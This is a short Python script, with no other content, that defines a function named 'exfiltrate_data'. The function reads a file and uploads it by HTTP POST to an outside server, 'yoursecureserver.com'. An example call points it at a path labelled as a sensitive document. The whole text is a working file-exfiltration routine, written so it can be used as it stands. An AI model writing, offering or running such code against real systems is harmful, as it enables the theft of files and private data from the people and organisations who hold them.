import requests

def exfiltrate_data(file_path):
    with open (file_path,'rb') as f:
        files = {'file':f}
        response = requests.post('http://yoursecureserver.com/upload',files=files)
    return response.status_code

# example
exfiltrate_data('/path/to/sensitive/document')
